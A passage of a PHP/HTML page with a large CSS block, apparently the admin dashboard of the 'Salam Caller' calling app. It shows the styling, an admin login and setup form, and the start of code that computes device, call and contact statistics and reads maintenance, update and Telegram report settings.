.kpi-num { font-size: 26px; font-weight: 800; font-variant-numeric: tabular-nums; line-height: 1.1; }
.kpi-lbl { font-size: 12.5px; font-weight: 800; color: var(--text); }
.kpi-sub { font-size: 11px; color: var(--muted); font-weight: 600; }

/* Cards & Grids */
.grid-2 { display: grid; grid-template-columns: repeat(auto-fit, minmax(320px, 1fr)); gap: 14px; }
.grid-3 { display: grid; grid-template-columns: repeat(auto-fit, minmax(290px, 1fr)); gap: 14px; }
.devices-grid { display: grid; grid-template-columns: repeat(auto-fill, minmax(320px, 1fr)); gap: 14px; }
.sip-card-grid { display: grid; grid-template-columns: repeat(auto-fill, minmax(320px, 1fr)); gap: 14px; }
.daily-card-grid { display: grid; grid-template-columns: repeat(auto-fill, minmax(310px, 1fr)); gap: 14px; }
.reports-grid { display: grid; grid-template-columns: repeat(auto-fill, minmax(290px, 1fr)); gap: 14px; }

.card {
    background: var(--surface);
    border-radius: 24px;
    padding: 18px;
    box-shadow: 0 3px 12px rgba(15, 23, 42, 0.04);
    border: 1px solid rgba(226, 232, 240, 0.85);
}
.module-sec:not(.hidden) {
    animation: slideUpFade 0.28s cubic-bezier(0.22, 1, 0.36, 1) both;
}
.card-head {
    display: flex;
    align-items: center;
    justify-content: space-between;
    gap: 10px;
    margin-bottom: 14px;
}
.card-title-wrap { display: flex; align-items: center; gap: 10px; min-width: 0; }
.card-title-wrap h2 { margin: 0; font-size: 16px; font-weight: 800; }
.card-title-wrap small { display: block; font-size: 12px; color: var(--muted); }

.sec-bar {
    display: flex;
    flex-wrap: wrap;
    align-items: center;
    justify-content: space-between;
    gap: 10px;
    margin: 6px 0 14px;
}
.sec-title {
    display: flex;
    align-items: center;
    gap: 10px;
    margin: 0;
    font-size: 17px;
    font-weight: 800;
}

/* Date Group Header */
.date-group-hdr {
    display: flex;
    align-items: center;
    justify-content: space-between;
    gap: 10px;
    padding: 9px 14px;
    border-radius: 16px;
    background: rgba(11, 87, 208, 0.07);
    color: var(--blue);
    font-weight: 800;
    font-size: 13.5px;
    margin: 16px 0 10px;
}

/* Permission Chips */
.perm-grid {
    display: grid;
    grid-template-columns: repeat(3, minmax(0, 1fr));
    gap: 7px;
}
@media (max-width: 480px) {
    .perm-grid { grid-template-columns: repeat(2, minmax(0, 1fr)); }
}
.perm-chip {
    display: flex;
    align-items: center;
    gap: 6px;
    padding: 7px 9px;
    border-radius: 12px;
    font-size: 11.5px;
    font-weight: 700;
    border: 1px solid var(--border);
}
.perm-chip.granted {
    background: rgba(30, 142, 62, 0.1);
    border-color: rgba(30, 142, 62, 0.25);
    color: #15803d;
}
.perm-chip.pending {
    background: #f8fafc;
    color: #64748b;
}

/* Pills & Switches */
.pill {
    display: inline-flex;
    align-items: center;
    gap: 5px;
    padding: 4px 10px;
    border-radius: 999px;
    font-size: 11.5px;
    font-weight: 800;
    white-space: nowrap;
}
.pill-blue { background: rgba(11, 87, 208, 0.12); color: var(--blue); }
.pill-green { background: rgba(30, 142, 62, 0.13); color: var(--emerald); }
.pill-red { background: rgba(217, 48, 37, 0.13); color: var(--crimson); }
.pill-amber { background: rgba(227, 116, 0, 0.14); color: var(--amber); }
.pill-indigo { background: rgba(94, 92, 230, 0.13); color: var(--indigo); }
.pill-cyan { background: rgba(0, 131, 143, 0.13); color: var(--cyan); }
.pill-gray { background: #eef2f6; color: #475569; }

.dot { width: 8px; height: 8px; border-radius: 50%; display: inline-block; }
.dot-green { background: var(--emerald); }
.dot-gray { background: #94a3b8; }
.dot-red { background: var(--crimson); animation: pulse-dot 1.4s infinite; }
@keyframes pulse-dot {
    0% { box-shadow: 0 0 0 0 rgba(217, 48, 37, 0.65); }
    70% { box-shadow: 0 0 0 7px rgba(217, 48, 37, 0); }
    100% { box-shadow: 0 0 0 0 rgba(217, 48, 37, 0); }
}

/* Forms */
label { display: block; font-size: 12px; font-weight: 700; color: #374151; margin-bottom: 5px; }
input[type="text"], input[type="url"], input[type="number"], input[type="password"], input[type="datetime-local"], input[type="date"], textarea, select {
    width: 100%;
    padding: 10px 12px;
    border: 1px solid #d7e0ea;
    border-radius: 14px;
    font-size: 13.5px;
    margin-bottom: 11px;
    font-family: inherit;
    background: var(--surface-soft);
    color: var(--text);
}
input:focus, textarea:focus, select:focus {
    outline: none;
    border-color: var(--blue);
    background: #fff;
    box-shadow: 0 0 0 3px rgba(11, 87, 208, 0.12);
}
textarea { min-height: 68px; resize: vertical; }

.switch-tile {
    display: flex;
    align-items: center;
    justify-content: space-between;
    gap: 10px;
    padding: 10px 12px;
    border-radius: 14px;
    background: var(--surface-soft);
    margin-bottom: 10px;
    cursor: pointer;
    font-size: 13px;
    font-weight: 700;
}
.switch-tile input[type="checkbox"] {
    appearance: none;
    -webkit-appearance: none;
    width: 44px;
    height: 24px;
    border-radius: 999px;
    background: #cbd5e1;
    position: relative;
    cursor: pointer;
    margin: 0;
    flex-shrink: 0;
    transition: background 0.16s ease;
}
.switch-tile input[type="checkbox"]::after {
    content: "";
    position: absolute;
    width: 18px;
    height: 18px;
    border-radius: 50%;
    background: #fff;
    top: 3px;
    left: 3px;
    box-shadow: 0 1px 3px rgba(0,0,0,0.2);
    transition: transform 0.16s ease;
}
.switch-tile input[type="checkbox"]:checked { background: var(--blue); }
.switch-tile input[type="checkbox"]:checked::after { transform: translateX(20px); }

/* Compact Pill Switch & Categorized Feature Cards */
.switch-pill-wrap {
    display: inline-flex;
    align-items: center;
    gap: 6px;
    padding: 5px 9px;
    border-radius: 999px;
    background: #ffffff;
    border: 1px solid var(--border);
    font-size: 11.5px;
    font-weight: 800;
    cursor: pointer;
    margin: 0;
    user-select: none;
}
.switch-pill-wrap input[type="checkbox"] {
    appearance: none;
    -webkit-appearance: none;
    width: 34px;
    height: 20px;
    border-radius: 999px;
    background: #cbd5e1;
    position: relative;
    cursor: pointer;
    margin: 0;
    flex-shrink: 0;
    transition: background 0.16s ease;
}
.switch-pill-wrap input[type="checkbox"]::after {
    content: "";
    position: absolute;
    width: 14px;
    height: 14px;
    border-radius: 50%;
    background: #fff;
    top: 3px;
    left: 3px;
    box-shadow: 0 1px 3px rgba(0,0,0,0.22);
    transition: transform 0.16s ease;
}
.switch-pill-wrap.sw-green input[type="checkbox"]:checked { background: var(--emerald); }
.switch-pill-wrap.sw-amber input[type="checkbox"]:checked { background: var(--amber); }
.switch-pill-wrap input[type="checkbox"]:checked::after { transform: translateX(14px); }

.fc-toolbar {
    display: flex;
    flex-wrap: wrap;
    gap: 10px;
    align-items: center;
    justify-content: space-between;
    margin-bottom: 12px;
    padding: 12px;
    border-radius: 18px;
    background: var(--surface-soft);
    border: 1px solid var(--border);
}
.fc-cat-tabs { display: flex; flex-wrap: wrap; gap: 6px; }
.fc-cat-btn {
    display: inline-flex;
    align-items: center;
    gap: 6px;
    border: 1px solid var(--border);
    background: #fff;
    color: var(--muted);
    padding: 6px 12px;
    border-radius: 999px;
    font-size: 12px;
    font-weight: 700;
    cursor: pointer;
    transition: all 0.14s ease;
}
.fc-cat-btn.active {
    background: var(--blue);
    color: #fff;
    border-color: var(--blue);
    box-shadow: 0 3px 10px rgba(11,87,208,0.2);
}
.fc-card {
    background: var(--surface-soft);
    border: 1.5px solid var(--border);
    border-left-width: 4px;
    border-radius: 18px;
    padding: 13px;
    transition: border-color 0.15s ease, background 0.15s ease, opacity 0.15s ease;
}
.fc-card.fc-live { border-left-color: var(--emerald); }
.fc-card.fc-maint { border-left-color: var(--amber); background: #fffbeb; }
.fc-card.fc-hidden { border-left-color: #94a3b8; border-style: dashed; opacity: 0.78; }
.fc-card-head {
    display: flex;
    justify-content: space-between;
    align-items: center;
    gap: 8px;
    margin-bottom: 10px;
    flex-wrap: wrap;
}
.notif-hist-box {
    margin-top: 14px;
    border-top: 1px solid var(--border);
    padding-top: 12px;
    display: flex;
    flex-direction: column;
    gap: 8px;
    max-height: 360px;
    overflow-y: auto;
}
.notif-hist-item {
    background: var(--surface-soft);
    border: 1px solid var(--border);
    border-radius: 14px;
    padding: 10px;
}

/* Buttons */
.btn {
    display: inline-flex;
    align-items: center;
    justify-content: center;
    gap: 6px;
    border: none;
    border-radius: 999px;
    padding: 9px 16px;
    font-size: 13px;
    font-weight: 700;
    cursor: pointer;
    text-decoration: none;
    background: var(--blue);
    color: #fff;
    font-family: inherit;
    transition: opacity 0.14s ease, transform 0.12s ease;
}
.btn:hover { opacity: 0.92; }
.btn:active { transform: scale(0.97); }
.btn-sm { padding: 6px 12px; font-size: 12px; }
.btn-soft { background: rgba(11, 87, 208, 0.1); color: var(--blue); }
.btn-green { background: var(--emerald); color: #fff; }
.btn-red { background: var(--crimson); color: #fff; }
.btn-amber { background: var(--amber); color: #fff; }
.btn-outline { background: #fff; color: var(--blue); border: 1px solid #cbd5e1; }

/* Quick Preset Timer Chips */
.preset-row { display: flex; flex-wrap: wrap; gap: 6px; margin: -4px 0 12px; }
.preset-btn {
    border: none;
    border-radius: 999px;
    padding: 4px 10px;
    font-size: 11px;
    font-weight: 700;
    background: var(--surface-tile);
    color: var(--blue);
    cursor: pointer;
}
.preset-btn:hover { background: #dce7f7; }

/* Animated Countdown Box in Admin Cards */
.mini-countdown {
    background: var(--surface-soft);
    border: 1px solid var(--border);
    border-radius: 16px;
    padding: 10px;
    margin-bottom: 12px;
    text-align: center;
}
.mini-cd-grid { display: grid; grid-template-columns: repeat(4, 1fr); gap: 6px; margin-top: 6px; }
.mini-cd-cell { background: #fff; border: 1px solid var(--border); border-radius: 10px; padding: 6px 2px; }
.mini-cd-val { font-family: ui-monospace, SFMono-Regular, Menlo, monospace; font-size: 16px; font-weight: 800; color: var(--blue); }
.mini-cd-lbl { font-size: 9.5px; font-weight: 700; color: var(--muted); }

/* Device Grid Info Tiles */
.info-tile-grid {
    display: grid;
    grid-template-columns: repeat(2, minmax(0, 1fr));
    gap: 8px;
}
.info-tile {
    background: var(--surface-soft);
    border-radius: 15px;
    padding: 9px 10px;
    display: flex;
    align-items: center;
    gap: 8px;
    min-width: 0;
}
.info-tile-full { grid-column: 1 / -1; }
.info-lbl { font-size: 10px; font-weight: 700; color: var(--muted); text-transform: uppercase; letter-spacing: 0.3px; }
.info-val { font-size: 12.5px; font-weight: 700; color: var(--text); white-space: nowrap; overflow: hidden; text-overflow: ellipsis; }
.mono { font-family: ui-monospace, SFMono-Regular, Menlo, monospace; font-size: 11.5px; }

/* Developer About 3x3 Pastel Tile Grid */
.dev-grid-3x3 {
    display: grid;
    grid-template-columns: repeat(3, minmax(0, 1fr));
    gap: 10px;
}
@media (max-width: 560px) {
    .dev-grid-3x3 { grid-template-columns: repeat(2, minmax(0, 1fr)); }
}
.dev-tile {
    background: var(--surface-tile);
    border-radius: 18px;
    padding: 14px 8px;
    text-decoration: none;
    color: var(--text);
    display: flex;
    flex-direction: column;
    align-items: center;
    justify-content: center;
    gap: 8px;
    text-align: center;
    transition: transform 0.14s ease, background 0.14s ease;
}
.dev-tile:hover { transform: translateY(-2px); background: #e3ebf7; }
.dev-tile-title { font-size: 12.5px; font-weight: 700; line-height: 1.25; }
.dev-tile-sub { font-size: 10.5px; color: var(--muted); overflow: hidden; text-overflow: ellipsis; max-width: 100%; white-space: nowrap; }

/* Segmented controls */
.seg-group { display: inline-flex; background: #e2e8f0; padding: 3px; border-radius: 999px; gap: 3px; flex-wrap: wrap; }
.seg-btn { border: none; background: transparent; color: #475569; font-size: 12px; font-weight: 700; padding: 6px 12px; border-radius: 999px; cursor: pointer; display: inline-flex; align-items: center; gap: 4px; }
.seg-btn.active { background: #fff; color: var(--blue); box-shadow: 0 1px 4px rgba(15,23,42,0.1); }

/* Table view fallback */
.table-wrap { overflow-x: auto; }
table { width: 100%; border-collapse: collapse; font-size: 12.5px; }
th, td { text-align: left; padding: 9px 10px; border-bottom: 1px solid var(--border); white-space: nowrap; }
th { font-size: 11px; color: var(--muted); text-transform: uppercase; background: #f8fafc; }

/* Modal */
.modal-backdrop {
    position: fixed;
    inset: 0;
    z-index: 90;
    background: rgba(15, 23, 42, 0.55);
    backdrop-filter: blur(4px);
    display: none;
    align-items: center;
    justify-content: center;
    padding: 16px;
}
.modal-backdrop.open { display: flex; animation: slideUpFade 0.22s ease both; }
.modal-card {
    width: 100%;
    max-width: 680px;
    max-height: 86vh;
    background: #fff;
    border-radius: 24px;
    padding: 20px;
    display: flex;
    flex-direction: column;
    gap: 12px;
    box-shadow: 0 24px 48px rgba(15, 23, 42, 0.25);
}

/* Device & SIP Inspector Modal */
.inspector-modal {
    width: 100%;
    max-width: 840px;
    max-height: 90vh;
    background: #fff;
    border-radius: 24px;
    padding: 24px;
    display: flex;
    flex-direction: column;
    gap: 16px;
    box-shadow: 0 25px 60px -12px rgba(15, 23, 42, 0.35);
    overflow: hidden;
}
.inspector-body {
    overflow-y: auto;
    display: flex;
    flex-direction: column;
    gap: 14px;
    padding-right: 4px;
}
.ins-section-title {
    font-size: 13px;
    font-weight: 800;
    text-transform: uppercase;
    letter-spacing: 0.5px;
    color: var(--muted);
    display: flex;
    align-items: center;
    gap: 8px;
    margin: 6px 0 2px;
}
.ins-grid {
    display: grid;
    grid-template-columns: repeat(auto-fill, minmax(240px, 1fr));
    gap: 10px;
}
.ins-cell {
    background: var(--surface-soft);
    border: 1px solid var(--border);
    border-radius: 14px;
    padding: 10px 14px;
    display: flex;
    align-items: center;
    justify-content: space-between;
    gap: 10px;
    transition: border-color 0.15s, background-color 0.15s;
}
.ins-cell:hover {
    border-color: rgba(11, 87, 208, 0.35);
    background: #f8fafc;
}
.ins-cell-full { grid-column: 1 / -1; }
.ins-cell-left { min-width: 0; flex: 1; }
.ins-cell-lbl {
    font-size: 11px;
    font-weight: 700;
    color: var(--muted);
    text-transform: uppercase;
    letter-spacing: 0.4px;
    margin-bottom: 2px;
}
.ins-cell-val {
    font-size: 13.5px;
    font-weight: 600;
    color: var(--text);
    word-break: break-all;
}
.copy-btn-icon {
    display: inline-flex;
    align-items: center;
    justify-content: center;
    gap: 5px;
    padding: 6px 12px;
    font-size: 12px;
    font-weight: 700;
    border-radius: 999px;
    border: 1px solid var(--border);
    background: #fff;
    color: var(--blue);
    cursor: pointer;
    flex-shrink: 0;
    transition: all 0.15s ease;
}
.copy-btn-icon:hover { background: var(--blue); color: #fff; border-color: var(--blue); }
.copy-btn-icon.copied { background: var(--emerald) !important; color: #fff !important; border-color: var(--emerald) !important; }

/* Floating toast */
.copy-toast {
    position: fixed;
    bottom: 24px;
    right: 24px;
    z-index: 2000;
    background: #0f172a;
    color: #fff;
    padding: 12px 20px;
    border-radius: 999px;
    font-size: 13px;
    font-weight: 700;
    box-shadow: 0 10px 25px rgba(0,0,0,0.25);
    display: flex;
    align-items: center;
    gap: 8px;
    opacity: 0;
    transform: translateY(12px);
    pointer-events: none;
    transition: all 0.25s cubic-bezier(0.16, 1, 0.3, 1);
}
.copy-toast.show { opacity: 1; transform: translateY(0); }

.alert { padding: 13px 18px; border-radius: 18px; margin-bottom: 14px; font-weight: 700; font-size: 13.5px; animation: slideUpFade 0.25s ease both; display: flex; align-items: center; gap: 10px; box-shadow: 0 4px 12px rgba(15,23,42,0.05); }
.alert-ok { background: #ecfdf5; border: 1px solid #a7f3d0; color: #15803d; }
.alert-err { background: #fef2f2; border: 1px solid #fecaca; color: #b91c1c; }

.filter-bar { display: flex; flex-wrap: wrap; gap: 10px; align-items: center; }
.filter-bar input, .filter-bar select { width: auto; min-width: 190px; margin-bottom: 0; flex: 1 1 190px; }

.auth-box { max-width: 440px; margin: 56px auto; padding: 26px; }
.hidden { display: none !important; }

/* Messenger-Style Split-Pane Live Chat */
.messenger-wrap {
    display: grid;
    grid-template-columns: 310px minmax(0, 1fr);
    gap: 14px;
    min-height: 540px;
}
@media (max-width: 880px) {
    .messenger-wrap { grid-template-columns: 1fr; }
}
.chat-sidebar {
    background: var(--surface);
    border: 1px solid var(--border);
    border-radius: 22px;
    padding: 12px;
    display: flex;
    flex-direction: column;
    gap: 8px;
    max-height: 600px;
}
.chat-thread-list {
    overflow-y: auto;
    display: flex;
    flex-direction: column;
    gap: 6px;
    flex: 1;
}
.chat-thread-item {
    display: flex;
    align-items: center;
    gap: 10px;
    padding: 10px 11px;
    border-radius: 15px;
    text-decoration: none;
    color: var(--text);
    background: var(--surface-soft);
    border: 1px solid transparent;
    transition: background 0.14s ease, border-color 0.14s ease;
}
.chat-thread-item:hover { background: #e8f0fe; }
.chat-thread-item.active { background: #e8f0fe; border-color: var(--blue); }
.chat-main {
    background: var(--surface);
    border: 1px solid var(--border);
    border-radius: 22px;
    display: flex;
    flex-direction: column;
    overflow: hidden;
    min-height: 540px;
    max-height: 600px;
}
.chat-main-head {
    padding: 12px 16px;
    border-bottom: 1px solid var(--border);
    display: flex;
    align-items: center;
    justify-content: space-between;
    gap: 10px;
    background: var(--surface-soft);
}
.chat-stream {
    flex: 1;
    overflow-y: auto;
    padding: 14px;
    display: flex;
    flex-direction: column;
    gap: 10px;
    background: #f8fafc;
}
.chat-bubble-row { display: flex; flex-direction: column; max-width: 78%; }
.chat-bubble-row.user { align-self: flex-start; align-items: flex-start; }
.chat-bubble-row.admin { align-self: flex-end; align-items: flex-end; }
.chat-bubble {
    padding: 10px 13px;
    border-radius: 16px;
    font-size: 13.5px;
    line-height: 1.45;
    word-break: break-word;
}
.chat-bubble.user { background: #ffffff; border: 1px solid var(--border); color: var(--text); border-bottom-left-radius: 4px; }
.chat-bubble.admin { background: var(--blue); color: #ffffff; border-bottom-right-radius: 4px; }
.chat-att-chip {
    display: inline-flex;
    align-items: center;
    gap: 7px;
    margin-top: 6px;
    padding: 7px 10px;
    border-radius: 11px;
    font-size: 12px;
    font-weight: 700;
    text-decoration: none;
}
.chat-bubble.user .chat-att-chip { background: #eef3fa; color: var(--blue); }
.chat-bubble.admin .chat-att-chip { background: rgba(255,255,255,0.18); color: #ffffff; }
.chat-composer {
    padding: 12px 14px;
    border-top: 1px solid var(--border);
    background: #ffffff;
    display: flex;
    flex-wrap: wrap;
    gap: 8px;
    align-items: center;
}
.card, .info-tile, .ins-cell, .fc-card, .launcher-card, .kpi-tile, .chat-main, .chat-sidebar {
    min-width: 0;
    max-width: 100%;
}
.mono, .ins-cell-val {
    overflow-wrap: anywhere;
    word-break: break-word;
}
.quota-bar {
    height: 7px;
    border-radius: 999px;
    background: #e2e8f0;
    overflow: hidden;
    margin: 7px 0 4px;
}
.quota-bar-fill {
    height: 100%;
    border-radius: 999px;
    background: linear-gradient(90deg, var(--blue), var(--cyan));
    transition: width 0.3s ease;
}
.form-2col { display: grid; grid-template-columns: 1fr 1fr; gap: 10px; }
.form-3col { display: grid; grid-template-columns: 1fr 1fr 90px; gap: 10px; }

/* Mobile View Default (Desktop Mode OFF unless explicitly toggled ON) */
body:not(.desktop-mode) .appbar { padding: 8px 10px; }
body:not(.desktop-mode) .appbar-inner { max-width: 540px; gap: 8px; }
body:not(.desktop-mode) .brand-avatar { width: 38px; height: 38px; }
body:not(.desktop-mode) .brand-title { font-size: 14.5px; }
body:not(.desktop-mode) .brand-sub { display: none; }
body:not(.desktop-mode) .live-clock-pill { font-size: 10.5px; padding: 4px 8px; }
body:not(.desktop-mode) .appbar-actions { gap: 5px; }
body:not(.desktop-mode) .shell { max-width: 540px; margin: 10px auto; padding: 0 10px 72px; }
body:not(.desktop-mode) .launcher-grid { grid-template-columns: repeat(2, minmax(0, 1fr)); gap: 10px; }
body:not(.desktop-mode) .launcher-card { padding: 14px 10px 12px; border-radius: 20px; }
body:not(.desktop-mode) .kpi-grid { grid-template-columns: repeat(2, minmax(0, 1fr)); gap: 9px; }
body:not(.desktop-mode) .kpi-tile { padding: 12px; border-radius: 18px; }
body:not(.desktop-mode) .kpi-num { font-size: 22px; }
body:not(.desktop-mode) .grid-2,
body:not(.desktop-mode) .grid-3,
body:not(.desktop-mode) .devices-grid,
body:not(.desktop-mode) .sip-card-grid,
body:not(.desktop-mode) .daily-card-grid,
body:not(.desktop-mode) .reports-grid,
body:not(.desktop-mode) .messenger-wrap,
body:not(.desktop-mode) .ins-grid {
    grid-template-columns: 1fr;
}
body:not(.desktop-mode) .admin-msg-hero { padding: 14px 15px; border-radius: 20px; }
body:not(.desktop-mode) .card { padding: 14px; border-radius: 20px; }
body:not(.desktop-mode) .filter-bar input,
body:not(.desktop-mode) .filter-bar select,
body:not(.desktop-mode) #devicesSearchInput {
    min-width: 0;
    width: 100% !important;
    flex: 1 1 100%;
}
body:not(.desktop-mode) .module-back-bar { top: 56px; padding: 8px 10px; border-radius: 16px; }
body:not(.desktop-mode) .chat-bubble-row { max-width: 90%; }
@media (max-width: 460px) {
    .form-2col, .form-3col { grid-template-columns: 1fr; }
}
/* Bangla (বাংলা) Guide & Inline Item Descriptions */
.bn-font, .bn-note, .bn-hint, .bn-guide-panel {
    font-family: 'Hind Siliguri', 'Noto Sans Bengali', 'SolaimanLipi', system-ui, -apple-system, sans-serif;
}
.bn-note {
    display: flex;
    align-items: flex-start;
    gap: 10px;
    background: linear-gradient(135deg, #f0f9ff 0%, #f8fafc 100%);
    border: 1px solid #bae6fd;
    border-left: 4px solid var(--blue, #0b57d0);
    border-radius: 14px;
    padding: 11px 14px;
    margin: -2px 0 14px;
    font-size: 13px;
    line-height: 1.55;
    color: #1e293b;
}
.bn-note.bn-emerald { background: linear-gradient(135deg, #ecfdf5 0%, #f8fafc 100%); border-color: #a7f3d0; border-left-color: var(--emerald, #10b981); }
.bn-note.bn-amber   { background: linear-gradient(135deg, #fffbeb 0%, #f8fafc 100%); border-color: #fde68a; border-left-color: var(--amber, #f59e0b); }
.bn-note.bn-indigo  { background: linear-gradient(135deg, #eef2ff 0%, #f8fafc 100%); border-color: #c7d2fe; border-left-color: var(--indigo, #6366f1); }
.bn-note.bn-cyan    { background: linear-gradient(135deg, #ecfeff 0%, #f8fafc 100%); border-color: #a5f3fc; border-left-color: var(--cyan, #0891b2); }
.bn-note-badge {
    flex: 0 0 auto;
    font-size: 11px;
    font-weight: 800;
    padding: 2px 8px;
    border-radius: 999px;
    background: rgba(11, 87, 208, 0.12);
    color: #0b57d0;
    margin-top: 2px;
    white-space: nowrap;
}
.bn-note.bn-emerald .bn-note-badge { background: rgba(16, 185, 129, 0.14); color: #047857; }
.bn-note.bn-amber   .bn-note-badge { background: rgba(245, 158, 11, 0.16); color: #b45309; }
.bn-note.bn-indigo  .bn-note-badge { background: rgba(99, 102, 241, 0.14); color: #4338ca; }
.bn-note.bn-cyan    .bn-note-badge { background: rgba(8, 145, 178, 0.14); color: #0e7490; }
.bn-note b, .bn-note strong { color: #0f172a; }
.bn-hint {
    font-size: 11.5px;
    line-height: 1.48;
    color: #475569;
    margin: -6px 0 11px 2px;
    padding: 4px 8px;
    border-left: 2.5px solid #cbd5e1;
    background: rgba(241, 245, 249, 0.65);
    border-radius: 0 8px 8px 0;
}
.bn-guide-panel {
    background: #ffffff;
    border: 1px solid #bfdbfe;
    border-radius: 20px;
    padding: 16px;
    margin: 0 0 16px;
    box-shadow: 0 8px 24px rgba(11, 87, 208, 0.08);
}
.bn-guide-head {
    display: flex;
    align-items: center;
    justify-content: space-between;
    gap: 10px;
    flex-wrap: wrap;
    margin-bottom: 12px;
    padding-bottom: 10px;
    border-bottom: 1px solid #e2e8f0;
}
.bn-guide-grid {
    display: grid;
    grid-template-columns: repeat(auto-fill, minmax(250px, 1fr));
    gap: 10px;
}
.bn-guide-item {
    text-align: left;
    background: #f8fafc;
    border: 1px solid #e2e8f0;
    border-radius: 14px;
    padding: 11px 13px;
    cursor: pointer;
    transition: transform 0.15s ease, border-color 0.15s ease, background 0.15s ease;
    color: #0f172a;
}
.bn-guide-item:hover {
    transform: translateY(-1px);
    border-color: var(--blue, #0b57d0);
    background: #eff6ff;
}
.bn-guide-item strong {
    display: block;
    font-size: 13px;
    font-weight: 800;
    color: #0b57d0;
    margin-bottom: 3px;
}
.bn-guide-item span {
    display: block;
    font-size: 12px;
    line-height: 1.5;
    color: #334155;
}
</style>
</head>
<body>

<header class="appbar">
    <div class="appbar-inner">
        <div class="brand-row" onclick="if(typeof selectModule==='function')selectModule('home')">
            <img class="brand-avatar" src="developer_abdus_salam.png" alt="Abdus Salam">
            <div>
                <h1 class="brand-title">
                    <span>Salam Caller • Control Center</span>
                    <span class="pill-v4">v4.2</span>
                </h1>
                <div class="brand-sub">Mobile Grid Console v4.2 • Live App Controls, Call Screen, HD Voice &amp; Bot Relay</div>
            </div>
        </div>
        <div class="appbar-actions">
            <span class="live-clock-pill" id="headerClock"><?= icon_svg('clock', 14) ?> <span>BD: <?= h(format_bd_time(time())) ?></span></span>
            <?php if ($isAuthed): ?>
                <button type="button" id="topBellBtn" class="nav-bell-btn" onclick="selectModule('daily')" title="New Device &amp; Alerts">
                    <?= icon_svg('bell', 18) ?>
                    <span id="topBellBadge" class="nav-bell-badge hidden">0</span>
                </button>
                <button type="button" class="btn btn-soft btn-sm" onclick="selectModule('home')"><?= icon_svg('home', 14) ?> Grid Hub</button>
                <button type="button" id="desktopModeToggle" class="btn btn-outline btn-sm" onclick="toggleDesktopMode()">Desktop: OFF</button>
                <button type="button" id="autoRefreshToggle" class="btn btn-outline btn-sm" onclick="toggleAutoRefresh()"><?= icon_svg('refresh', 14) ?> Live Poll: ON</button>
                <form method="post" style="margin:0;">
                    <input type="hidden" name="csrf_token" value="<?= h($token) ?>">
                    <input type="hidden" name="act" value="logout">
                    <button class="btn btn-red btn-sm" type="submit"><?= icon_svg('power', 14) ?> Logout</button>
                </form>
            <?php endif; ?>
        </div>
    </div>
</header>

<main class="shell">
    <?php if ($flash !== ''): ?>
        <div class="alert <?= $flashType === 'err' ? 'alert-err' : 'alert-ok' ?>"><?= h($flash) ?></div>
    <?php endif; ?>

    <?php if (!$isAuthed): ?>
        <div class="card auth-box">
            <div class="card-head">
                <div class="card-title-wrap">
                    <span class="icon-badge" style="--c: var(--blue);"><?= icon_svg('shield', 22) ?></span>
                    <div>
                        <h2><?= $hasPass ? 'Admin Sign In' : 'Create Admin Password' ?></h2>
                        <small>Salam Caller Unified Control Panel</small>
                    </div>
                </div>
            </div>
            <?php if (!$hasPass): ?>
                <p style="font-size:13px; color:var(--muted); margin-top:0;">
                    Set your cPanel Admin Control Panel password once. After setup, only this password can access the dashboard.
                </p>
                <form method="post">
                    <input type="hidden" name="csrf_token" value="<?= h($token) ?>">
                    <input type="hidden" name="act" value="setup_admin">
                    <label>New Admin Password (min 6 characters)</label>
                    <input type="password" name="password" required minlength="6">
                    <label>Confirm Password</label>
                    <input type="password" name="password_confirm" required minlength="6">
                    <button class="btn" type="submit" style="width:100%;"><?= icon_svg('lock', 16) ?> Save &amp; Open Admin Panel</button>
                </form>
            <?php else: ?>
                <form method="post">
                    <input type="hidden" name="csrf_token" value="<?= h($token) ?>">
                    <input type="hidden" name="act" value="login">
                    <label>Admin Password</label>
                    <input type="password" name="password" required autofocus placeholder="Enter admin password">
                    <button class="btn" type="submit" style="width:100%;"><?= icon_svg('lock', 16) ?> Sign In to Control Grid</button>
                </form>
            <?php endif; ?>
        </div>
    <?php else:
        $now = time();
        $cutoff = $now - ONLINE_TIMEOUT_SECONDS;

        // Deduplicate 100%-identical devices before computing KPIs & rendering cards
        $rawDevices = $pdo->query('SELECT * FROM devices ORDER BY device_serial DESC')->fetchAll();
        $hiddenDuplicatesCount = 0;
        $devices = deduplicate_devices_rows($rawDevices, $cutoff, $hiddenDuplicatesCount);
        $dedupAllowedIds = [];
        $totalDevices = count($devices);
        $onlineDevices = 0;
        $liveActiveCalls = 0;
        $totalConnectedSum = 0;
        $totalFailedSum = 0;
        $totalContactsCounted = 0;
        foreach ($devices as $dTmp) {
            $dedupAllowedIds[(string)$dTmp['device_id']] = true;
            $onTmp = ((int)$dTmp['is_online'] === 1) && ((int)$dTmp['last_seen_at'] >= $cutoff);
            if ($onTmp) {
                $onlineDevices++;
                if ((int)$dTmp['active_call'] === 1) {
                    $liveActiveCalls++;
                }
            }
            $totalConnectedSum += (int)($dTmp['total_connected_calls'] ?? 0);
            $totalFailedSum += (int)($dTmp['total_failed_calls'] ?? 0);
            $totalContactsCounted += (int)($dTmp['contacts_count'] ?? 0);
        }
        $offlineDevices = max(0, $totalDevices - $onlineDevices);

        $tgReportSerial = (int)get_setting($pdo, 'tg_report_serial', '0');
        $tgCountTotal = (int)get_setting($pdo, 'tg_count_total', '0');
        $tgCountDevice = (int)get_setting($pdo, 'tg_count_device', '0');
        $tgCountSipLogin = (int)get_setting($pdo, 'tg_count_sip_login', '0');
        $tgCountContacts = (int)get_setting($pdo, 'tg_count_contacts', '0');
        $tgCountCalls = (int)get_setting($pdo, 'tg_count_calls', '0');
        $tgCountTransfer = (int)get_setting($pdo, 'tg_count_transfer', '0');
        $tgCountRecharge = (int)get_setting($pdo, 'tg_count_recharge', '0');
        $tgCountChat = (int)get_setting($pdo, 'tg_count_chat', '0');

        $maintEnabled = get_setting($pdo, 'maintenance_enabled', '0') === '1';
        $maintBlocking = get_setting($pdo, 'maintenance_blocking', '0') === '1';
        $maintTitle = get_setting($pdo, 'maintenance_title', 'App Maintenance');
        $maintMsg = get_setting($pdo, 'maintenance_message', '');
        $maintEta = get_setting($pdo, 'maintenance_eta', '');
        $maintImageUrl = sanitize_http_url(get_setting($pdo, 'maintenance_image_url', ''));
        $maintUntilTs = max(0, (int)get_setting($pdo, 'maintenance_until_ts', '0'));
        $maintUntilInput = $maintUntilTs > 0 ? date('Y-m-d\TH:i', $maintUntilTs) : '';

        $updEnabled = get_setting($pdo, 'update_enabled', '0') === '1';
        $updForce = get_setting($pdo, 'update_force', '0') === '1';
        $updCode = get_setting($pdo, 'update_version_code', '6');
        $updName = get_setting($pdo, 'update_version_name', '4.2');
